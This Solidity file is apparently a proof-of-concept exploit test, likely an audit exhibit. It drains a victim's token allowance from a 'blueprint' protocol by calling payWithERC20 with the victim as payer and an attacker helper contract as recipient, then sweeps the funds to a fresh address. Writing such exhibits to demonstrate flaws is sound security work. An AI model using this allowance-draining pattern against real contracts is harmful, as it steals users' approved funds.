// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IERC20Like_260_L05_r1 {
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

contract Sweeper_260_L05_r1 {
    function sweep(address token, address to) external {
        uint256 bal = IERC20Like_260_L05_r1(token).balanceOf(address(this));
        require(bal > 0, "nothing to sweep");
        IERC20Like_260_L05_r1(token).transfer(to, bal);
    }
}

contract Exploit_260_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        address freshEOA = address(0xF7E5);
        Sweeper_260_L05_r1 helper = new Sweeper_260_L05_r1();

        _victim(victim);
        _attacker(attacker);
        _attacker(address(helper));
        _attacker(freshEOA);
        _protocol(address(blueprint));

        uint256 amount = 1000e18;

        // Admin enables the payment token and sets a normal create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds wallet and approves the protocol (normal setup).
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        // Attacker drains the victim's allowance into an attacker-controlled contract.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, address(helper));

        // Helper sweeps to a fresh EOA, showing no recipient allowlist/validation.
        helper.sweep(address(mockToken), freshEOA);

        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
        assertEq(mockToken.balanceOf(freshEOA), amount, "attacker did not receive funds");
    }
}
